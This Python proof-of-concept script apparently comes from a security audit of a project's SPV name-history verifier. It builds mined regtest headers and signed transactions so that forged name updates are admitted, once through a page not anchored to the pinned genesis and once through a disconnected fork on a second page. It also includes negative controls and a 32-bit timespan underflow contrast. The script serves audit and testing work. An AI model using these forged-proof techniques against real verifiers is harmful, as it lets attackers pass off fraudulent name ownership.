#!/usr/bin/env python3
"""
PoC for H-S2-12 (Class I, HIGH):
Tier-2 SPV Consensus & Boundary Bugs (`tools/seallink_verifier.py:14703-14725, 14940` + `tools/seallink_ref.py`):
  1. Class I Exploit 1A (Unseeded regtest `headers[0].height > 0` genesis bypass, L14709-14725):
     With `trusted_checkpoint=None` on `regtest`, sending `headers` starting at `height = 10` on a
     completely unanchored synthetic chain (never touching `self.pinned_genesis`!) is ADMITTED!
  2. Class I Exploit 1B (Page-2 Cursor-Fork Bypass, L14940):
     When Page 2 starts at `headers[0].height = 2 > expected_cursor.height = 1` on a DIFFERENT FORK
     (`headers[0].prev_block_hash != expected_cursor.last_block_hash`), `prev_h_u (1)` is absent from
     `header_hashes_by_h ({2, 3})`, skipping L14940 and ADMITTING forged `OP_NAME_UPDATE`s on a disconnected fork!
  3. Class II Contrasts:
     - Unsigned `uint32` `actual_timespan = prev_block_time - epoch_start_time` underflow wraps to
       `4,838,400` (`16x` easier target) vs Python signed clamp `302,400` (`tools/seallink_ref.py:5022`).
     - Non-SealLink P2WSH registrar skips BIP-143 ECDSA in `tools/seallink_ref.py:4774-4781` (undocumented in spec).
"""
from __future__ import annotations

from pathlib import Path
import struct
import sys

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

REGTEST_NBITS = 0x207FFFFF


def _der_u(val: int) -> bytes:
    b = val.to_bytes((val.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def _sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc-ecdsa:" + sk_b + z32), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    assert r_pt is not None
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    if sv_i > sl._N // 2:
        sv_i = sl._N - sv_i
    body = _der_u(rv) + _der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def _build_raw_tx(ver: int, vins: list[tuple[bytes, int, bytes, int, list[bytes]]], vouts: list[tuple[int, bytes]]) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def _mine_header(ver: int, prev_hash_le: bytes, merkle_root_le: bytes, ntime: int) -> tuple[bytes, bytes]:
    target = sl.bits_to_target(REGTEST_NBITS)
    prefix = struct.pack("<I", ver) + prev_hash_le + merkle_root_le + struct.pack("<II", ntime, REGTEST_NBITS)
    for nonce in range(1000000):
        hdr = prefix + struct.pack("<I", nonce)
        h_le = sl.dsha256(hdr)
        if int.from_bytes(h_le, "little") <= target:
            return hdr, h_le
    raise RuntimeError("failed to mine regtest header")


def _build_tx_and_block(prev_raw: bytes, new_spk: bytes, sk: bytes, pk_hex: str, prev_hash_le: bytes, ntime: int, height: int) -> tuple[bytes, dict, bytes, bytes]:
    prev_t = sl.parse_raw_tx(prev_raw)
    utx = sl.parse_raw_tx(_build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [])], [(1000, new_spk)]))
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_hex)) + b"\x88\xac"
    sh = sl.compute_bip143_sighash(utx, 0, sc, 1000, 0x01)
    wit = [_sign_ecdsa_der(sh, sk, 0x01), bytes.fromhex(pk_hex)]
    tx_raw = _build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, wit)], [(1000, new_spk)])
    tx_t = sl.parse_raw_tx(tx_raw)
    w_res = b"\x00" * 32
    w_comm = sl.dsha256(sl.dsha256(b"\x00" * 32 + tx_t["wtxid_le"]) + w_res)
    cb_raw = _build_raw_tx(1, [(b"\x00" * 32, 0xFFFFFFFF, b"\x01\x01", 0xFFFFFFFF, [w_res])], [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + w_comm)])
    cb_t = sl.parse_raw_tx(cb_raw)
    hdr, h_le = _mine_header(0x00010004, prev_hash_le, sl.dsha256(cb_t["txid_le"] + tx_t["txid_le"]), ntime)
    proof = {
        "block_hash": h_le[::-1].hex(),
        "block_header_hex": hdr.hex(),
        "block_height": height,
        "coinbase_merkle_branch": [tx_t["txid"]],
        "coinbase_tx_hex": cb_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "tx_hex": tx_raw.hex(),
        "tx_index": 1,
        "txid_branch": [cb_t["txid"]],
        "wtxid_branch": ["00" * 32],
        "wtxid_coinbase_branch": [tx_t["wtxid"]],
    }
    return tx_raw, proof, hdr, h_le


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    t0 = 1700000000
    real_gen_hdr, real_gen_le = _mine_header(1, b"\x00" * 32, sl.dsha256(b"real-gen-12"), t0)
    real_gen_hex = real_gen_le[::-1].hex()

    sk1 = sl.sha256(b"h-s2-12-sk1")
    pk1 = sl.compressed_pubkey(sk1)
    pol1 = {"kind": "key", "pk": pk1}
    spk1, _ = sl.compile_script_policy(pol1)
    name = "id/fork-target"
    rand = sl.sha256(b"h-s2-12-rand")[:20]
    prev_new_raw = _build_raw_tx(
        0x7100, [(b"\x88" * 32, 0, b"", 0xFFFFFFFF, [])],
        [(1000, sl.encode_name_output("NAME_NEW", spk1, hash20=sl.hash160(rand + name.encode())))],
    )
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=name.encode(), rand=rand, value=b"{}")

    v = sv.Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=real_gen_hex,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "artifact-notarization"},
    )

    # =========================================================================
    # EXPLOIT 1A: Unseeded regtest headers[0].height = 10 completely skips pinned_genesis!
    # =========================================================================
    fake_prev_le = b"\x99" * 32  # Disconnected from real_gen_hex!
    fh10_hdr, fh10_le = _mine_header(0x00010004, fake_prev_le, sl.dsha256(b"fake10"), t0 + 6000)
    fu_raw_a, pf_fu_a, fh11_hdr, _ = _build_tx_and_block(prev_new_raw, fu_spk, sk1, pk1, fh10_le, t0 + 6600, height=11)
    fu_txid_a = sl.parse_raw_tx(fu_raw_a)["txid"]

    page_unanchored = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": real_gen_hex,  # Claims real genesis!
        "name": name,
        "registration": {"txid": fu_txid_a, "vout": 0},
        "limit": 10,
        "has_more": False,
        "headers": [
            {"height": 10, "header_hex": fh10_hdr.hex()},  # NEVER touches height 0 / pinned_genesis!
            {"height": 11, "header_hex": fh11_hdr.hex()},
        ],
        "updates": [pf_fu_a],
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page_unanchored, require_jsonschema=True) is None
    res_1a = v.verify_tier2_name_history_page(page_unanchored, pol1, trusted_checkpoint=None)
    assert res_1a.verdict == "ADMIT", f"Expected Class I genesis bypass ADMIT, got {res_1a}"

    # Negative control for 1A: If headers[0].height == 0 with wrong genesis hash -> TICKET_PROOF_INVALID!
    fake_gen_hdr, _ = _mine_header(1, b"\x00" * 32, sl.dsha256(b"wrong-gen-12"), t0)
    page_bad_gen = {**page_unanchored, "headers": [{"height": 0, "header_hex": fake_gen_hdr.hex()}], "updates": []}
    res_1a_ctrl = v.verify_tier2_name_history_page(page_bad_gen, pol1, trusted_checkpoint=None)
    assert res_1a_ctrl.verdict == "REFUSE" and res_1a_ctrl.refusal_code == "TICKET_PROOF_INVALID"

    # =========================================================================
    # EXPLOIT 1B: Page-2 Cursor-Fork Bypass when headers[0].height > expected_cursor.height!
    # =========================================================================
    # Real Page 1: heights 0..1 anchored on real_gen_hex
    fu_raw_r, pf_fu_r, h1_r_hdr, h1_r_le = _build_tx_and_block(prev_new_raw, fu_spk, sk1, pk1, real_gen_le, t0 + 600, height=1)
    fu_txid_r = sl.parse_raw_tx(fu_raw_r)["txid"]
    p1_cur = {
        "name": name,
        "registration": {"txid": fu_txid_r, "vout": 0},
        "txid": fu_txid_r,
        "vout": 0,
        "height": 1,
        "owner_policy": pol1,
        "registration_height": 1,
        "h_seg": 1,
        "last_block_hash": h1_r_le[::-1].hex(),
        "last_tx_index": 1,
        "entries_seen": 1,
        "writer_verified": True,
        "tip_value_validated": True,
        "custody_broken": False,
    }
    # Fork Page 2: starts at height=2 (> cursor.height=1) whose prev_block_hash is aa*32 != h1_r_le!
    fork_h2_hdr, fork_h2_le = _mine_header(0x00010004, b"\xaa" * 32, sl.dsha256(b"fork-h2"), t0 + 1200)
    upd_spk = sl.encode_name_output("NAME_UPDATE", spk1, name=name.encode(), value=b"{}")
    _, pf_fork_u1, fork_h3_hdr, _ = _build_tx_and_block(fu_raw_r, upd_spk, sk1, pk1, fork_h2_le, t0 + 1800, height=3)

    page2_fork = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": real_gen_hex,
        "name": name,
        "registration": {"txid": fu_txid_r, "vout": 0},
        "cursor_txid": fu_txid_r,
        "cursor_vout": 0,
        "cursor_height": 1,
        "cursor_owner_policy": pol1,
        "limit": 10,
        "has_more": False,
        "headers": [
            {"height": 2, "header_hex": fork_h2_hdr.hex()},  # prev_block_hash == aa*32 != h1_r_le!
            {"height": 3, "header_hex": fork_h3_hdr.hex()},
        ],
        "updates": [pf_fork_u1],
    }
    assert sv.validate_against_schema("schemas/profile-artifact.schema.json#/$defs/Tier2NameHistoryPage", page2_fork, require_jsonschema=True) is None
    res_1b = v.verify_tier2_name_history_page(page2_fork, pol1, expected_cursor=p1_cur, trusted_checkpoint=None)
    assert res_1b.verdict == "ADMIT", f"Expected Class I cursor-fork bypass ADMIT, got {res_1b}"

    # Negative control for 1B: Including height=1 with a forked hash IS caught at L14940 -> TICKET_PROOF_INVALID!
    fork_h1_hdr, fork_h1_le = _mine_header(0x00010004, real_gen_le, sl.dsha256(b"wrong-h1"), t0 + 600)
    fork_h2b_hdr, fork_h2b_le = _mine_header(0x00010004, fork_h1_le, sl.dsha256(b"fork-h2b"), t0 + 1200)
    _, pf_fork_u1b, fork_h3b_hdr, _ = _build_tx_and_block(fu_raw_r, upd_spk, sk1, pk1, fork_h2b_le, t0 + 1800, height=3)
    page2_ctrl = {
        **page2_fork,
        "headers": [
            {"height": 1, "header_hex": fork_h1_hdr.hex()},
            {"height": 2, "header_hex": fork_h2b_hdr.hex()},
            {"height": 3, "header_hex": fork_h3b_hdr.hex()},
        ],
        "updates": [pf_fork_u1b],
    }
    res_1b_ctrl = v.verify_tier2_name_history_page(page2_ctrl, pol1, expected_cursor=p1_cur, trusted_checkpoint=None)
    assert res_1b_ctrl.verdict == "REFUSE" and res_1b_ctrl.refusal_code == "TICKET_PROOF_INVALID"

    # =========================================================================
    # CLASS II CONTRAST: Unsigned uint32 actual_timespan subtraction underflow
    # =========================================================================
    prev_bits = 0x1B00FFFF
    py_bits = sl.compute_namecoin_next_bits(prev_bits, epoch_start_time=2000000, prev_block_time=1999900, network="main")
    u32_diff = (1999900 - 2000000) & 0xFFFFFFFF  # 4294967196 -> clamps to 4,838,400 (4x target) instead of 302,400 (0.25x target)!
    u32_clamped = max(sl.NAMECOIN_MIN_TIMESPAN, min(sl.NAMECOIN_MAX_TIMESPAN, u32_diff))
    u32_bits = sl.target_to_bits(min(sl.NAMECOIN_POW_LIMIT_MAIN, (sl.bits_to_target(prev_bits) * u32_clamped) // sl.NAMECOIN_TARGET_TIMESPAN))
    assert sl.bits_to_target(u32_bits) // sl.bits_to_target(py_bits) == 16  # 16x difficulty consensus split!

    print("PASS H-S2-12 (Class I, HIGH): Confirmed unseeded regtest headers[0].height>0 genesis bypass (L14709-14725), Page-2 cursor-fork bypass (L14940), and Class II uint32 actual_timespan 16x target split.")


if __name__ == "__main__":
    main()
